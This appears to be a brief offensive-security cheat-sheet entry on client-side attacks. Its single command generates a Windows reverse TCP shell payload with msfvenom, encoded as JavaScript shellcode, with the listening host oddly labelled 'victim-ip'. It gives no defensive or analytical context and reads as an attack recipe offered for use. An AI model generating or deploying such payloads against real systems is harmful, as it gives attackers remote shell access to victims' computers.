## Goals
* To attack from client-side application.

## JavaScript payload
Unicode javascript payload
* msfvenom -p windows/shell_reverse_tcp LHOST=victim-ip LPORT=443 -f js_le -e generic/none